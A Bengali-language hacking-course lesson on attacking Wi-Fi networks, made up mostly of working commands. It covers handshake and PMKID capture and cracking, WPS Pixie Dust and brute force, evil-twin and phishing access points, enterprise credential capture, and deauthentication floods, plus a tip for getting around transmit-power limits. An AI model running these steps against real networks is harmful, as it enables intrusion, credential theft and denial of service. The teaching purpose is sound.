# ক্লাস ১৭: Wireless Hacking — WPA2/3, Evil Twin, PMKID, Deauth 📶

> **লেভেল:** Intermediate | **সময়:** ৪ ঘণ্টা | **পূর্বশর্ত:** Networking, Kali Linux (ক্লাস ০১)

---

## 🎯 এই ক্লাসে যা শিখব

- WiFi basics ও attack surface
- Monitor mode ও packet injection
- WPA2 4-way handshake capture ও crack
- PMKID attack (no client needed!)
- WPA3 attacks (SAE/Dragonfly)
- Evil Twin AP attack
- Deauthentication attack
- WPS attack (Pixie Dust, PIN)
- Enterprise WiFi attacks (PEAP/EAP)

---

## 📡 Setup ও Monitor Mode

```bash
# Wireless adapter (must support monitor mode + injection):
# Recommended: Alfa AWUS036ACH, AWUS036NHA
# Check support: airmon-ng (shows compatible chipsets)

# Check adapter
iwconfig            # list wireless interfaces
iw dev              # detailed info
airmon-ng           # check for traffic monitoring support

# Kill interfering processes
sudo airmon-ng check kill

# Enable monitor mode
sudo airmon-ng start wlan0
# Creates: wlan0mon (monitor interface)

# Or manually:
sudo ip link set wlan0 down
sudo iw wlan0 set type monitor
sudo ip link set wlan0 up

# Verify
iwconfig wlan0mon   # Mode: Monitor

# Packet injection test:
aireplay-ng --test wlan0mon
# "Injection is working!" → good

# Stop monitor mode after use
sudo airmon-ng stop wlan0mon

# ══════════════════════════════════════
# SCAN FOR NETWORKS
# ══════════════════════════════════════
sudo airodump-ng wlan0mon

# Focus on specific AP:
sudo airodump-ng -c 6 --bssid AA:BB:CC:DD:EE:FF -w capture wlan0mon
# -c = channel, --bssid = target AP MAC, -w = write to file

# Output files: capture-01.cap, capture-01.csv, capture-01.kismet.csv
```

---

## 🔓 WPA2 Handshake Attack

```bash
# ══════════════════════════════════════
# STEP 1: Capture handshake
# ══════════════════════════════════════

# Start capture on target AP:
sudo airodump-ng -c 6 --bssid TARGET_BSSID -w handshake_capture wlan0mon

# ══════════════════════════════════════
# STEP 2: Force handshake (deauth attack)
# ══════════════════════════════════════
# In another terminal — send deauth to force re-authentication:
sudo aireplay-ng --deauth 10 -a TARGET_BSSID -c CLIENT_MAC wlan0mon
# -a = AP MAC, -c = Client MAC
# Without -c = deauth ALL clients (more aggressive)

# Wait for "WPA handshake: AA:BB:CC:DD:EE:FF" in airodump output

# ══════════════════════════════════════
# STEP 3: Verify handshake
# ══════════════════════════════════════
aircrack-ng handshake_capture-01.cap
# Shows: "1 handshake" or "No valid..."

# Wireshark check:
wireshark handshake_capture-01.cap
# Filter: eapol → should see 4 EAPOL packets

# ══════════════════════════════════════
# STEP 4: Crack the handshake
# ══════════════════════════════════════

# aircrack-ng (CPU, slow):
aircrack-ng handshake_capture-01.cap -w /usr/share/wordlists/rockyou.txt

# hashcat (GPU, FAST!):
# Convert to hashcat format:
hcxtools: hcxpcapngtool handshake_capture-01.cap -o hash.hc22000

# Crack:
hashcat -m 22000 hash.hc22000 rockyou.txt
hashcat -m 22000 hash.hc22000 rockyou.txt -r /usr/share/hashcat/rules/best64.rule
hashcat -m 22000 hash.hc22000 -a 3 ?d?d?d?d?d?d?d?d  # 8-digit PIN

# If WPA handshake (old format):
hashcat -m 2500 capture.hccapx rockyou.txt  # legacy
```

---

## ⚡ PMKID Attack (No Client Needed!)

```bash
# PMKID: Can capture from AP beacon without connected clients!
# Much faster target acquisition

# ══════════════════════════════════════
# TOOL: hcxdumptool + hcxtools
# ══════════════════════════════════════
sudo apt install hcxdumptool hcxtools -y

# Stop NetworkManager etc:
sudo systemctl stop NetworkManager
sudo systemctl stop wpa_supplicant

# Start PMKID capture:
sudo hcxdumptool -i wlan0 --enable_status=1 -o pmkid_capture.pcapng
# Wait 30-60 seconds, try to get PMKIDs

# Convert:
hcxpcapngtool pmkid_capture.pcapng -o hashes.hc22000

# Check what was captured:
hcxpcapngtool pmkid_capture.pcapng --show
# Shows: PMKIDs and Handshakes captured

# Crack (same as handshake):
hashcat -m 22000 hashes.hc22000 rockyou.txt

# Target specific BSSID:
sudo hcxdumptool -i wlan0 --filterlist_ap=targets.txt --filtermode=2 -o out.pcapng
# targets.txt: one BSSID per line (AA:BB:CC:DD:EE:FF)

# ══════════════════════════════════════
# ONLINE CRACKING
# ══════════════════════════════════════
# If rockyou fails → online services:
# https://crackstation.net (paste hash)
# https://gpuhash.me (PMKID/WPA)
# Requires handshake in proper format
```

---

## 👥 Evil Twin AP Attack

```bash
# Create fake AP that looks like real one
# Deauth clients from real AP → they connect to you
# Capture credentials!

# ══════════════════════════════════════
# TOOL 1: hostapd-wpe (Enterprise attacks)
# ══════════════════════════════════════
sudo apt install hostapd-wpe

# Config: /etc/hostapd-wpe/hostapd-wpe.conf
interface=wlan0
driver=nl80211
ssid=TargetNetwork   # SAME as target!
channel=6
hw_mode=g
wpa=2

# Start:
sudo hostapd-wpe /etc/hostapd-wpe/hostapd-wpe.conf
# Captured credentials appear in: /var/log/hostapd-wpe.log

# ══════════════════════════════════════
# TOOL 2: airbase-ng (basic evil twin)
# ══════════════════════════════════════
# Deauth clients from real AP:
sudo aireplay-ng --deauth 0 -a TARGET_BSSID wlan0mon  # continuous

# Create evil twin on another adapter:
sudo airbase-ng -e "TargetNetwork" -c 6 wlan0mon2

# Configure bridge between evil AP ↔ internet (for captive portal attack)
# Use dnsmasq for DHCP + DNS
# Use apache for captive portal

# ══════════════════════════════════════
# TOOL 3: wifiphisher (automated)
# ══════════════════════════════════════
sudo pip3 install wifiphisher
sudo wifiphisher

# Interactive menu:
# Select target network
# Select phishing template:
#   - OAuth Login Page
#   - Firmware Upgrade (router update)
#   - Network Manager prompt (Linux)
#   - Browser plugin update
# Victim connects → sees fake page → enters credentials!

# Custom scenario:
sudo wifiphisher -e "TargetNetwork" \
    --phishing-pages-directory /path/to/custom/page
```

---

## 📶 WPS Attacks

```bash
# WPS: WiFi Protected Setup (PIN vulnerability)
# Many routers vulnerable to brute force!

# Check WPS enabled:
sudo wash -i wlan0mon            # passive scan
sudo wash -i wlan0mon --ignore-fcs  # fix FCS errors

# Reaver (WPS PIN brute force):
sudo reaver -i wlan0mon -b TARGET_BSSID -vv
# Very slow: ~4-10 hours for full PIN space (11000 attempts)

# Rate limiting bypass:
sudo reaver -i wlan0mon -b TARGET_BSSID -vv --no-associate
sudo reaver -i wlan0mon -b TARGET_BSSID -vv -d 3 -r 3:15  # delay

# ══════════════════════════════════════
# PIXIE DUST ATTACK (much faster!)
# ══════════════════════════════════════
# Some routers use weak random numbers → PIN cracked in seconds!
sudo reaver -i wlan0mon -b TARGET_BSSID -vv -K 1
# -K 1 = Pixie Dust mode

# OneShot (Pixie Dust tool):
git clone https://github.com/drygdryg/OneShot
sudo python3 oneshot.py -i wlan0 -b TARGET_BSSID -K  # Pixie Dust
sudo python3 oneshot.py -i wlan0 -b TARGET_BSSID -F  # known PINs

# After PIN found:
sudo reaver -i wlan0mon -b TARGET_BSSID -p FOUND_PIN -vv
# → Recovers WPA password!
```

---

## 🏢 Enterprise WiFi Attacks (EAP/PEAP)

```bash
# Enterprise WiFi uses 802.1X + RADIUS
# Users give: username + password to radius server
# Attack: Capture RADIUS password hash → crack offline!

# ══════════════════════════════════════
# EVIL TWIN FOR ENTERPRISE
# ══════════════════════════════════════

# hostapd-wpe: Captures MSCHAPv2 hashes
# Start hostapd-wpe with corporate SSID
# When user connects → you get:
# challenge: <hex_value>
# response: <hex_value>
# → NTLMv2 hash!

# Crack with asleap:
asleap -C CHALLENGE -R RESPONSE -W rockyou.txt

# Crack with hashcat:
# Convert to hashcat format first
# hashcat -m 5500 captured_hash rockyou.txt  # NetNTLMv1
# hashcat -m 5600 captured_hash rockyou.txt  # NetNTLMv2

# ══════════════════════════════════════
# PEAP/EAP-TTLS MiTM
# ══════════════════════════════════════
# If client doesn't validate certificate:
# 1. Evil Twin with self-signed cert
# 2. Client connects to our RADIUS (via evil twin)
# 3. We relay to real RADIUS → capture credentials

# Tool: eaphammer
git clone https://github.com/s0lst1c3/eaphammer
sudo python3 eaphammer --cert-wizard     # create certs
sudo python3 eaphammer -i wlan0 --channel 6 \
    --auth wpa-eap --essid "CorpNetwork" \
    --creds                               # capture mode
```

---

## 🛡️ Deauthentication Attack

```bash
# 802.11 management frames not authenticated (no encryption)
# → Spoof deauth frames to disconnect clients

# Single client deauth:
sudo aireplay-ng --deauth 10 -a AP_BSSID -c CLIENT_MAC wlan0mon

# All clients deauth:
sudo aireplay-ng --deauth 100 -a AP_BSSID wlan0mon

# Continuous (DoS):
sudo aireplay-ng --deauth 0 -a AP_BSSID wlan0mon
# Ctrl+C to stop

# MDK3 (mass deauth):
sudo apt install mdk3
sudo mdk3 wlan0mon d -b blacklist.txt -c 6
# Deauth entire channel!

# MDK4 (newer):
sudo mdk4 wlan0mon d -c 6    # deauth everything on channel 6

# ══════════════════════════════════════
# WPA3 / 802.11w (Protected Management Frames)
# ══════════════════════════════════════
# WPA3 networks with PMF: deauth doesn't work!
# But: not all WPA3 networks enforce PMF...
# Check: sudo wash -i wlan0mon (PMF column)

# WPA3 Dragonfly/SAE attacks:
# Dragonblood: github.com/vanhoefm/dragonblood
# Side-channel to recover password
```

---

## 🎩 Pro Tips

```bash
# Tip 1: Always check channel first
sudo airodump-ng wlan0mon -c 1,6,11  # most common channels

# Tip 2: Increase tx power (if legal in your country)
sudo iwconfig wlan0 txpower 30
sudo iw reg set BO           # Bolivia = high power limits

# Tip 3: Crack with rules (much better than wordlist alone)
hashcat -m 22000 hash.hc22000 rockyou.txt \
    -r /usr/share/hashcat/rules/best64.rule \
    -r /usr/share/hashcat/rules/toggles5.rule

# Common WiFi password patterns:
hashcat -m 22000 hash.hc22000 -a 3 ?d?d?d?d?d?d?d?d  # 8 digits
hashcat -m 22000 hash.hc22000 -a 3 ?u?l?l?l?l?l?d?d  # like "Admin01"

# Tip 4: Multiple adapters for evil twin
# wlan0: monitor mode (deauth)
# wlan1: fake AP (attack)

# Tip 5: Always get legal permission!
# In Bangladesh: Wireless telecom laws apply
# Use authorized lab networks / your own router

# Tip 6: GPS for wardriving
kismet -c wlan0mon
# Kismet + GPS → map all APs in your area
```

---

## ✅ চেকলিস্ট

- [ ] Monitor mode enable করেছি
- [ ] WPA2 handshake capture করেছি (airodump-ng)
- [ ] Deauth attack দিয়ে handshake force করেছি
- [ ] hashcat দিয়ে WPA2 crack করেছি
- [ ] PMKID attack করেছি (hcxdumptool)
- [ ] WPS Pixie Dust attack করেছি
- [ ] wifiphisher দিয়ে Evil Twin attack করেছি
- [ ] শুধু authorized network-এ practice করেছি
